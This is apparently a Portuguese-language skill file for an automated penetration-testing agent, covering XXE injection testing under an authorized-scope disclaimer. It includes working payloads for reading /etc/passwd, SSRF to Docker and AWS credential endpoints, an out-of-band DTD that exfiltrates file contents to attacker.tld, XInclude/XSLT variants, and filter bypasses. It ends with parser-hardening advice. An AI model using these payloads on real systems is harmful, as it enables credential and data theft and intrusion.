---
name: xxe
description: Teste de XXE para injeção de entidade externa, exposição de arquivo e SSRF via parsers XML
license: Apache-2.0
metadata:
  author: anubis
  category: exploit
  origin: strix-agents/vulnerabilities/xxe.md
---

# XXE

> Uso autorizado apenas. Nada aqui se aplica fora do escopo/RoE carregado em
> ``anubis.guard``. Alvo fora de escopo = pare.

## Quando usar
Teste de XXE para injeção de entidade externa, exposição de arquivo e SSRF via parsers XML

## Pré-requisitos / escopo
- Engajamento com escopo e autorização válidos (``anubis.guard.scope``); o alvo
  precisa estar in-scope antes de qualquer comando.
- Sandbox Kali ativo; proxy de evidência de pé quando houver tráfego HTTP.
- Perfil de ruído e budget definidos (``quiet``/``balanced``/``aggressive``).

## Procedimento
XML External Entity injection é uma falha de nível de parser que permite leitura de arquivos locais, SSRF para control planes internos, negação de serviço por expansão de entidade e, em algumas stacks, execução de código via XInclude/XSLT ou wrappers específicos de linguagem. Trate todo input XML como não confiável até o parser estar provado endurecido.

### Superfície de ataque

**Capacidades**
- Exposição de arquivo: ler arquivos e configuração do servidor
- SSRF: alcançar serviços de metadata, painéis admin internos, portas de serviço
- DoS: expansão de entidade (billion laughs), amplificação de recurso externo

**Superfícies de injeção**
- REST/SOAP/SAML/XML-RPC, uploads de arquivo (SVG, Office)
- geradores de PDF, pipelines de build/relatório, importers de config

**Transclusão**
- XInclude e `document()` de XSLT carregando recursos externos

### Alvos de alto valor

**Uploads de arquivo**
- SVG/MathML, Office (docx/xlsx/ods/odt), arquivos baseados em XML
- plist de Android/iOS, imports de config de projeto

**Protocolos**
- SOAP/XML-RPC/WebDAV/SAML (endpoints ACS)
- feeds RSS/Atom, renderers e conversores server-side

**Caminhos ocultos**
- Parâmetros: "xml", "upload", "import", "transform", "xslt", "xsl", "xinclude"
- headers de processing instruction

### Canais de detecção

#### Direto

- Exposição inline do conteúdo da entidade na resposta HTTP, na saída transformada ou em páginas de erro

#### Baseado em erro

- Force erros de parser que vazam fragmentos de caminho ou conteúdo de arquivo via mensagens interpoladas

#### OAST

- XXE cego via parameter entities e DTDs externos; confirme com callbacks DNS/HTTP
- Codifique dados em caminhos/parâmetros de request para exfiltrar secrets pequenos (hostnames, tokens)
- Use `interactsh-client -v` para o domínio de callback. Referencie-o como host
  do DTD externo (ex.: `<!ENTITY % ex SYSTEM "http://xyz.oast.fun/x.dtd">`)
  e leia o hit DNS/HTTP no stdout do interactsh.

#### Timing

- Busque recursos lentos ou não roteáveis para produzir diferenças de latência mensuráveis (timeouts de connect vs read)

### Payloads centrais

#### Arquivo local

```xml
<!DOCTYPE x [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<r>&xxe;</r>
```

```xml
<!DOCTYPE x [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]>
<r>&xxe;</r>
```

#### SSRF

```xml
<!DOCTYPE x [<!ENTITY xxe SYSTEM "http://127.0.0.1:2375/version">]>
<r>&xxe;</r>
```

```xml
<!DOCTYPE x [<!ENTITY xxe SYSTEM "http://169.254.170.2$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI">]>
<r>&xxe;</r>
```

#### Parameter entity OOB

```xml
<!DOCTYPE x [<!ENTITY % dtd SYSTEM "http://attacker.tld/evil.dtd"> %dtd;]>
```

evil.dtd:
```xml
<!ENTITY % f SYSTEM "file:///etc/hostname">
<!ENTITY % e "<!ENTITY &#x25; exfil SYSTEM 'http://%f;.attacker.tld/'>">
%e; %exfil;
```

### Vulnerabilidades-chave

#### Parameter entities

- Use parameter entities no subset da DTD para definir entidades secundárias que exfiltram conteúdo
- Funciona mesmo quando entidades gerais são sanitizadas na árvore XML

#### XInclude

```xml
<root xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include parse="text" href="file:///etc/passwd"/>
</root>
```

Eficaz onde a resolução de entidade está bloqueada mas o XInclude continua habilitado no pipeline.

#### Documento XSLT

Processadores XSLT conseguem buscar recursos externos via `document()`:

```xml
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
  <xsl:template match="/">
    <xsl:copy-of select="document('file:///etc/passwd')"/>
  </xsl:template>
</xsl:stylesheet>
```

Alvos: endpoints de transform, engines de relatório (XSLT/Jasper/FOP), consumidores de PI xml-stylesheet.

#### Wrappers de protocolo

- Java: `jar:`, `netdoc:`
- PHP: `php://filter`, `expect://` (quando o módulo está habilitado)
- Gopher: monte requests cruas para Redis/FCGI quando o cliente permite esquemas não-HTTP

### Técnicas de bypass

**Variantes de encoding**
- declarações UTF-16/UTF-7, quebras de linha mistas
- CDATA e comentários para evadir filtros ingênuos

**Variantes de DOCTYPE**
- PUBLIC vs SYSTEM, caixa mista `<!DoCtYpE>`
- subsets internos vs externos, tratamento de borda com múltiplos DOCTYPE

**Controles de rede**
- Se a rede está bloqueada mas o filesystem é legível, pivote para exposição de arquivo local
- Se arquivos estão bloqueados mas a rede está aberta, pivote para SSRF/OAST

### Contextos especiais

#### SOAP

```xml
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <!DOCTYPE d [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
    <d>&xxe;</d>
  </soap:Body>
</soap:Envelope>
```

#### SAML

- As assertions são assinadas em XML, mas parsers XML a montante, antes da verificação de assinatura, ainda podem processar entities/XInclude
- Teste endpoints ACS com sondas mínimas

#### SVG e renderers

- SVG inline e renderers server-side SVG→PNG/PDF processam XML
- Tente leitura de arquivo local via entities/XInclude

#### Documentos Office

- OOXML (docx/xlsx/pptx) são ZIPs contendo XML
- Insira payloads em document.xml, rels ou drawing XML e repacote

### Metodologia de teste

1. **Inventarie os consumidores** - endpoints, parsers de upload, jobs em background, ferramentas CLI, conversores, SDKs de terceiros
2. **Sondas de capacidade** - o parser aceita DOCTYPE? Resolve entidades externas? Permite acesso à rede? Suporta XInclude/XSLT?
3. **Estabeleça o oráculo** - formato do erro, diffs de length/ETag, callbacks OAST
4. **Escale** - payloads de file/SSRF direcionados
5. **Valide paridade** - as mesmas opções de parser têm que valer em REST, SOAP, SAML, uploads de arquivo e jobs em background

### Validação

1. Entregue um payload mínimo provando a capacidade do parser (DOCTYPE/XInclude/XSLT)
2. Demonstre acesso controlado (caminho de arquivo ou URL interna) com evidência reproduzível
3. Confirme canais cegos com OAST e correlacione com a request que disparou
4. Mostre consistência entre canais (ex.: mesmo comportamento nos caminhos de upload e SOAP)
5. Delimite o impacto: arquivos/dados exatos alcançados ou alvos internos provados

### Falsos positivos

- DOCTYPE aceito, mas entidades não resolvidas e nenhuma transclusão alcançável
- filtros ou sandboxes que emitem strings de entidade literalmente (sem IO realizado)
- mocks/stubs que simulam sucesso sem acesso a rede/arquivo
- XML processado só client-side (sem parse no servidor)

### Impacto

- Exposição de credenciais/chaves/configs, código e secrets de ambiente
- Acesso a serviços de metadata/token de cloud e painéis admin internos
- Negação de serviço via expansão de entidade ou recursos externos lentos
- Execução de código via XSLT/expect:// em stacks inseguras

### Dicas de operador

1. Prefira OAST primeiro; é a confirmação mais discreta em caminhos parecidos com produção
2. Quando o conteúdo é sanitizado, use erro e diffs de length/ETag
3. Sonde XInclude/XSLT; muitas vezes continuam habilitados depois de desligarem a resolução de entidade
4. Mire o SSRF em portas internas conhecidas (kubelet, Docker, Redis, metadata) antes de hosts públicos
5. Em uploads, repacote OOXML/SVG em vez de XML avulso; muitas apps fazem parse disso implicitamente
6. Mantenha payloads mínimos; evite billion-laughs barulhento a menos que esteja testando DoS especificamente
7. Teste processadores de background separadamente; eles costumam usar configurações de parser diferentes
8. Valide as opções do parser em código/config; não confie em WAF para bloquear DOCTYPE
9. Combine com path traversal e desserialização onde o XML toca sistemas downstream
10. Documente o comportamento exato do parser por stack; as defesas têm que casar com as bibliotecas e flags reais

### Resumo

XXE é eliminado endurecendo os parsers: proíba DOCTYPE, desligue a resolução de entidade externa e desligue o acesso à rede para processadores e transformadores XML em todos os caminhos de código.

## Evidência a capturar
- Requisição e resposta HTTP verbatim (par request/response do proxy),
- PoC mínimo executável e os passos exatos de reprodução,
- Resultado observado que prova o impacto (dado vazado, execução, bypass).

## Saída esperada
Findings verificados (status ``verified``/``reproducible``) com severidade, CVSS, classificação OWASP e evidência vinculada.
